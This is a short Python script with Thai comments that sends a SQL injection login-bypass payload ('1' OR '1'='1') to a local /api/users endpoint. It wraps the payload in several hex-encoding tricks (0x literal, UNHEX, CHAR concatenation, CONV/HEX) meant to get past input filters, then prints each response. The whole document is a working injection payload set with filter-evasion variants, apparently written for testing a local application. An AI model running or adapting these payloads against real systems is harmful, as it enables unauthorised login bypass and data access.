#!/usr/bin/env python3
import requests
import binascii

# SQL Injection payload แบบ normal
normal_payload = "1' OR '1'='1"

# แปลง payload เป็น Hex
hex_payload = binascii.hexlify(normal_payload.encode('utf-8')).decode('utf-8')

print(f"Normal Payload: {normal_payload}")
print(f"Hex Payload: {hex_payload}")

# Test with different hex encoding methods
payloads = [
    # Basic Hex
    f"0x{hex_payload}",
    
    # MySQL UNHEX function
    f"UNHEX('{hex_payload}')",
    
    # Concatenated hex chars
    ''.join([f"CHAR(0x{hex(ord(c))[2:]})" for c in normal_payload]),
    
    # MySQL HEX function bypass
    f"CONV(HEX('{normal_payload}'), 16, 10)"
]

base_url = "http://localhost/api/users"

for i, payload in enumerate(payloads, 1):
    print(f"\n--- Test {i}: {payload[:50]}... ---")
    
    data = {
        "username": payload,
        "password": "test123"
    }
    
    try:
        response = requests.post(base_url, data=data, timeout=5)
        print(f"Status: {response.status_code}")
        print(f"Response: {response.text[:200]}...")
        
    except requests.exceptions.RequestException as e:
        print(f"Error: {e}")